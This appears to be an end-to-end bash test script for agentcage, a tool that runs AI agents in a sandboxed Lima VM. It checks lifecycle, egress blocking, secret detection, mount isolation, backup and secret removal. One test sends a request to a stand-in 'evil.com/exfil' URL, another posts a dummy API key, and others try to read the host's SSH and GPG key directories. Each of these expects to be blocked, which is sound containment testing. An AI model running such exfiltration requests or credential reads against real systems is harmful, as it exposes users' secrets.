#!/usr/bin/env bash
# Phase 7: VM Mode — Lifecycle & Core Security
source "$(dirname "$0")/lib.sh"
preflight_check "$AGENTCAGE" podman curl jq limactl
phase_header 7 "VM Mode — Lifecycle & Core Security"

if [ ! -e /dev/kvm ] && [ "$(uname)" = "Linux" ]; then
  echo "WARNING: /dev/kvm not found — VM tests will likely fail"
fi

CAGE="e2e-vm"
CONFIGS="$(dirname "$0")/configs"
PORT="${E2E_PORT_VM:-19080}"
BASE="http://localhost:$PORT"
VM_NAME="agentcage-$CAGE"

destroy_cage "$CAGE"
register_cage "$CAGE"

# Build the agent image on the host
echo "Building basic-agent image..."
podman build -t basic-agent "$REPO_ROOT/tests/e2e/fixtures/agent" >/dev/null 2>&1

echo "Creating VM cage (this takes a few minutes)..."
export E2E_PORT_VM="$PORT"
# Output goes to a log rather than the terminal: this create is EXPECTED
# to fail routinely (the agent image isn't inside the VM yet — it's
# transferred and the services started by hand just below), so the #317
# failure dump would be noise on every run. It is kept, not discarded,
# because when the VM itself never comes up it is the only record of why.
CREATE_LOG=$(mktemp)
create_cage "$CONFIGS/vm.yaml" >"$CREATE_LOG" 2>&1 || true

# The cage service may fail because the image isn't in the VM yet
# Transfer it and start manually
if ! limactl shell "$VM_NAME" -- podman image exists localhost/basic-agent:latest 2>/dev/null; then
  echo "Transferring agent image into VM..."
  if ! podman save localhost/basic-agent:latest | limactl shell "$VM_NAME" -- podman load >/dev/null 2>&1; then
    e2e_fail "7.0" "Agent image transfer into VM" "VM '$VM_NAME' unreachable; cage create output follows"
    grep -vE '^\s*$' "$CREATE_LOG" | head -60
    print_results; exit 1
  fi
fi
rm -f "$CREATE_LOG"

# Start services
limactl shell "$VM_NAME" -- systemctl --user reset-failed 2>/dev/null || true
limactl shell "$VM_NAME" -- systemctl --user start "${CAGE}-cage.service" 2>/dev/null || true

echo "Waiting for VM cage readiness (up to 240s)..."
if ! wait_ready "$BASE" 240; then
  e2e_fail "7.0" "VM cage readiness" "not ready within 240s"
  "$AGENTCAGE" cage logs "$CAGE" -s egress -n 20 2>/dev/null || true
  print_results; exit 1
fi

# ── VM Lifecycle ────────────────────────────────────────────────────
e2e_timer_start
VM_STATUS=$(limactl list --json "$VM_NAME" 2>/dev/null \
  | jq -r '.status // "unknown"' 2>/dev/null || echo "unknown")
if [ "$VM_STATUS" = "Running" ]; then
  e2e_pass "7.1" "VM created and running"
else
  e2e_fail "7.1" "VM created and running" "status: $VM_STATUS"
fi

assert_http 200 "$BASE/" "7.2" "Health check" --max-time 10

assert_output_contains "7.3" "Verify command" "passed" \
  "$AGENTCAGE" cage verify "$CAGE"

assert_output_contains "7.4" "Show command (isolation=vm)" "vm" \
  "$AGENTCAGE" cage show "$CAGE"

assert_output_contains "7.5" "List command" "$CAGE" \
  "$AGENTCAGE" cage list

# ── VM Core Security ────────────────────────────────────────────────
assert_http 200 "$BASE/fetch?url=https://httpbin.org/get" "7.6" "Allowed domain" --max-time 10
assert_http_any "403|502" "$BASE/fetch?url=https://evil.com/exfil" "7.7" "Blocked domain" --max-time 10

assert_http 200 "$BASE/check-secret" "7.8" "Secret detection (flagged, default)" \
  --max-time 10 -X POST -H "Content-Type: application/json" \
  -d '{"key":"sk-ant-api03-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}'

assert_http 200 "$BASE/check-secret" "7.9" "Clean POST allowed" \
  --max-time 10 -X POST -H "Content-Type: application/json" \
  -d '{"data":"harmless"}'

# ── VM Observability ────────────────────────────────────────────────
assert_cmd_ok "7.10" "Logs: cage" "$AGENTCAGE" cage logs "$CAGE" -s cage -n 5
assert_cmd_ok "7.11" "Logs: egress" "$AGENTCAGE" cage logs "$CAGE" -s egress -n 5

assert_output_contains "7.13" "Audit entries" '"decision"' \
  "$AGENTCAGE" cage audit "$CAGE" --json-lines -n 5

assert_output_contains "7.14" "Audit filter (blocked)" '"blocked"' \
  "$AGENTCAGE" cage audit "$CAGE" -d blocked --json-lines

# HAR
e2e_timer_start
HAR_FILE=$(e2e_mktemp e2e-vm-har .har)
if "$AGENTCAGE" cage har "$CAGE" --view inbound -o "$HAR_FILE" >/dev/null 2>&1; then
  e2e_pass "7.15" "HAR export (VM)"
else
  e2e_fail "7.15" "HAR export (VM)" "har command failed"
fi
rm -f "$HAR_FILE"

# ── VM Mount Isolation ──────────────────────────────────────────────
#
# Two different homes are in play, and which one an assertion means is
# the whole point of this block:
#
#   * The HOST's home. `~` below is expanded by the host shell before
#     limactl is even called, so `ls ~/.ssh` asks the guest about the
#     *host's* path — `/home/luca/.ssh`. That is exactly what 7.16-7.18
#     want to know: lima.yaml.j2 mounts two named directories and not
#     the whole home, so the host's private files must not be reachable
#     under their own paths inside the guest.
#   * The GUEST's own home, `/home/<user>.guest`. Lima creates it, puts
#     its own `authorized_keys` in it, and it is where the vm backend
#     pushes the quadlets (`mkdir -p ~/.config/containers/systemd`, run
#     through a guest-side shell). Nothing about it is a host mount.
#
# 7.21 asked about the host's `~/.config/containers/systemd` and had
# failed since the home mount was narrowed: that path is not mounted and
# never should be. Rewriting the isolation assertions to use the guest
# home instead would be worse — 7.17 would then find Lima's own
# `authorized_keys` and fail. So the two groups quote differently on
# purpose: expanded on the host above, single-quoted for the guest here.
assert_cmd_fail "7.16" "Host home dir NOT mounted" \
  limactl shell "$VM_NAME" -- ls ~/Documents

assert_cmd_fail "7.17" "Host SSH keys NOT accessible" \
  limactl shell "$VM_NAME" -- ls ~/.ssh

assert_cmd_fail "7.18" "Host GPG keys NOT accessible" \
  limactl shell "$VM_NAME" -- ls ~/.gnupg

assert_cmd_ok "7.19" "Config dir mounted" \
  limactl shell "$VM_NAME" -- ls ~/.config/agentcage/

assert_cmd_fail "7.20" "Config dir read-only" \
  limactl shell "$VM_NAME" -- touch ~/.config/agentcage/testfile

# Guest-side `$HOME`: single-quoted so the host shell leaves it alone.
assert_cmd_ok "7.21" "Quadlets pushed to the guest home" \
  limactl shell "$VM_NAME" -- sh -c 'ls "$HOME"/.config/containers/systemd/'

assert_cmd_ok "7.22" "State dir mounted (rw)" \
  limactl shell "$VM_NAME" -- ls ~/.local/share/agentcage/

# ── VM Domain Management ───────────────────────────────────────────
assert_output_contains "7.27" "List domains" "httpbin.org" \
  "$AGENTCAGE" domain list "$CAGE"

e2e_timer_start
if "$AGENTCAGE" domain add "$CAGE" example.com >/dev/null 2>&1; then
  e2e_pass "7.28" "Add domain"
else
  e2e_fail "7.28" "Add domain" "command failed"
fi

e2e_timer_start
if "$AGENTCAGE" domain rm "$CAGE" example.com >/dev/null 2>&1; then
  e2e_pass "7.30" "Remove domain"
else
  e2e_fail "7.30" "Remove domain" "command failed"
fi

# ── VM Lifecycle Management ─────────────────────────────────────────
e2e_timer_start
echo "Stopping VM cage..."
if "$AGENTCAGE" cage stop "$CAGE" >/dev/null 2>&1; then
  e2e_pass "7.32" "Stop VM cage"
else
  e2e_fail "7.32" "Stop VM cage"
fi

e2e_timer_start
VM_STATUS=$(limactl list --json "$VM_NAME" 2>/dev/null \
  | jq -r '.status // "unknown"' 2>/dev/null || echo "unknown")
if [ "$VM_STATUS" = "Stopped" ]; then
  e2e_pass "7.33" "VM stopped"
else
  e2e_fail "7.33" "VM stopped" "status: $VM_STATUS"
fi

e2e_timer_start
echo "Starting VM cage..."
"$AGENTCAGE" cage start "$CAGE" >/dev/null 2>&1
if wait_ready "$BASE" 240; then
  e2e_pass "7.34" "Start VM cage"
else
  e2e_fail "7.34" "Start VM cage" "not ready after start"
fi

e2e_timer_start
echo "Restarting VM cage..."
"$AGENTCAGE" cage restart "$CAGE" >/dev/null 2>&1
if wait_ready "$BASE" 240; then
  e2e_pass "7.36" "Restart VM cage"
else
  e2e_fail "7.36" "Restart VM cage" "not ready after restart"
fi

# ── VM Exec ─────────────────────────────────────────────────────────
assert_output_contains "7.38" "Exec in VM cage" "hello" \
  "$AGENTCAGE" cage exec "$CAGE" -s cage -- echo hello

assert_output_contains "7.39" "Exec in VM egress" "hello" \
  "$AGENTCAGE" cage exec "$CAGE" -s egress -- echo hello

# ── VM Backup ───────────────────────────────────────────────────────
# A vm cage's named volumes live in its Lima guest. `cage backup` used
# to export them from host podman only, so the archive came out without
# them and said nothing (#419). The marker is written straight into the
# guest's volume, and has to come back out of the archive's tar.
e2e_timer_start
BACKUP_FILE=$(e2e_mktemp e2e-vm-backup .tar.gz)
MARKER="vm-volume-$$"
if limactl shell "$VM_NAME" -- podman unshare sh -c \
     "echo $MARKER > \"\$(podman volume inspect e2e-vm-data --format '{{.Mountpoint}}')/marker\"" \
     2>/dev/null \
   && "$AGENTCAGE" cage backup "$CAGE" -o "$BACKUP_FILE" >/dev/null 2>&1; then
  _vol=$(tar -xzOf "$BACKUP_FILE" agentcage-backup/volumes/e2e-vm-data.tar 2>/dev/null \
    | tar -xO --wildcards '*marker' 2>/dev/null || true)
  if [ "$_vol" = "$MARKER" ]; then
    e2e_pass "7.39b" "Backup carries the VM's named volume"
  else
    e2e_fail "7.39b" "Backup carries the VM's named volume" "marker not in archive: '${_vol}'"
  fi
else
  e2e_fail "7.39b" "Backup carries the VM's named volume" "marker write or backup failed"
fi

# 7.39c: a secret set on the running cage survives an egress restart
# inside the VM. The host has no part in that restart (systemd does the
# same after a crash), so the value has to be in the VM's podman store
# already. Set twice: the first declares the rule, the second is the
# plain `secret set` that used to delete the VM's copy.
e2e_timer_start
for value in vm-secret-value-first vm-secret-value-second; do
  echo "$value" | "$AGENTCAGE" secret set "$CAGE" VM_KEY --declare --inject-to httpbin.org >/dev/null 2>&1 || true
done
limactl shell --workdir / "$VM_NAME" -- systemctl --user daemon-reload 2>/dev/null || true
limactl shell --workdir / "$VM_NAME" -- systemctl --user restart "${CAGE}-egress.service" 2>/dev/null || true
VALUE=$(limactl shell --workdir / "$VM_NAME" -- sh -c \
  'systemctl --user is-active --quiet '"$CAGE"'-egress.service && podman unshare cat "$XDG_RUNTIME_DIR/agentcage/'"$CAGE"'/secrets/VM_KEY"' 2>/dev/null) || true
if [ "$VALUE" = "vm-secret-value-second" ]; then
  e2e_pass "7.39c" "New secret value survives an egress restart in the VM"
else
  e2e_fail "7.39c" "New secret value survives an egress restart in the VM" \
    "egress not active, or its staged value is '$VALUE'"
fi

# 7.39d: `secret rm` removes the secret from the VM's podman store and
# from the host's, where `cage restore` leaves a copy that the next
# deploy would bring back.
e2e_timer_start
podman secret rm "$CAGE.VM_KEY" >/dev/null 2>&1 || true
echo -n leftover | podman secret create "$CAGE.VM_KEY" - >/dev/null 2>&1
"$AGENTCAGE" secret rm "$CAGE" VM_KEY >/dev/null 2>&1 || true
LEFT=""
podman secret inspect "$CAGE.VM_KEY" >/dev/null 2>&1 && LEFT="$LEFT host"
[ -n "$(limactl shell --workdir / "$VM_NAME" -- podman secret ls --noheading --filter name="$CAGE.VM_KEY" 2>/dev/null)" ] && LEFT="$LEFT VM"
if [ -z "$LEFT" ]; then
  e2e_pass "7.39d" "secret rm leaves no copy in the VM or on the host"
else
  e2e_fail "7.39d" "secret rm leaves no copy in the VM or on the host" "still in:$LEFT"
fi
podman secret rm "$CAGE.VM_KEY" >/dev/null 2>&1 || true

# ── VM Destroy ──────────────────────────────────────────────────────
e2e_timer_start
echo "Destroying VM cage..."
if "$AGENTCAGE" cage destroy "$CAGE" -y >/dev/null 2>&1; then
  e2e_pass "7.40" "Destroy VM cage"
  E2E_CAGES_TO_CLEANUP=()  # already destroyed
else
  e2e_fail "7.40" "Destroy VM cage"
fi

e2e_timer_start
if ! limactl list --json "$VM_NAME" >/dev/null 2>&1; then
  e2e_pass "7.41" "VM gone"
else
  e2e_fail "7.41" "VM gone" "Lima instance still exists"
fi

e2e_timer_start
if [ ! -f ~/.config/agentcage/lima/lima.yaml ]; then
  e2e_pass "7.42" "No leftover config"
else
  e2e_fail "7.42" "No leftover config"
fi

print_results
